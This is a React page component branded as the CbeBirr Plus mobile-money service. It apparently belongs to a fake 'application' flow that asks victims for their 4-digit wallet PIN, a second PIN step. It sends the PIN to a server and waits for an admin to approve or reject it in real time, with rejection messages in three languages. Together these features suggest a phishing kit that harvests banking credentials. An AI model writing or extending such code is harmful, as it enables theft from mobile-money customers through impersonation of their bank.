import { createFileRoute } from "@tanstack/react-router";
import { useState } from "react";
import { toast } from "sonner";
import { Loader2 } from "lucide-react";
import { ProgressHeader } from "../components/ProgressHeader";
import { DigitBoxes } from "../components/DigitBoxes";
import { useStageSync } from "../hooks/useStageSync";
import { submitApplicationStep } from "../server/applications.server";
import { useLang } from "../lib/i18n";

export const Route = createFileRoute("/second-pin")({ component: SecondPinPage });

function SecondPinPage() {
  const { lang } = useLang();
  const { app, waiting, setWaiting, rejected } = useStageSync(["second_pin"], "second_pin_waiting_admin");
  const [pin, setPin] = useState("");

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!/^\d{4}$/.test(pin)) return;
    setWaiting(true);
    try {
      await submitApplicationStep({
        data: {
          id: localStorage.getItem("cbe-app-id")!,
          secret: localStorage.getItem("cbe-app-secret")!,
          step: "second_pin",
          value: pin
        }
      });
      setPin("");
    } catch (err: any) {
      setWaiting(false);
      toast.error(err.message);
    }
  };

  const rejMsg = lang === "am" ? app?.rejection_message_am : lang === "om" ? app?.rejection_message_om : app?.rejection_message_en;

  return (
    <div className="mx-auto max-w-md px-4 py-8">
      <ProgressHeader step={4} />
      <div className="rounded-2xl border border-border bg-card p-6 text-center shadow-sm">
        <img src="/cbebirr-plus-logo.jpg" alt="CbeBirr Plus" className="mx-auto mb-4 h-16 w-auto rounded-lg" />
        <h1 className="text-xl font-bold">Confirm Your Application</h1>
        <p className="mt-1 mb-5 text-sm text-foreground/70">Enter your 4-digit CbeBirr Plus PIN to confirm Application</p>

        {rejected && rejMsg && (
          <div className="mb-4 rounded-xl bg-destructive/10 p-3 text-xs font-medium text-destructive">{rejMsg}</div>
        )}

        <form onSubmit={handleSubmit} className="space-y-6">
          <DigitBoxes length={4} value={pin} onChange={setPin} masked disabled={waiting} />
          <button
            disabled={waiting || pin.length !== 4}
            type="submit"
            className="flex w-full items-center justify-center gap-2 rounded-xl bg-primary py-3.5 text-sm font-bold text-primary-foreground disabled:opacity-60"
          >
            {waiting && <Loader2 className="h-4 w-4 animate-spin" />}
            {waiting ? "Confirming Application…" : "Confirm Application"}
          </button>
        </form>
      </div>
    </div>
  );
}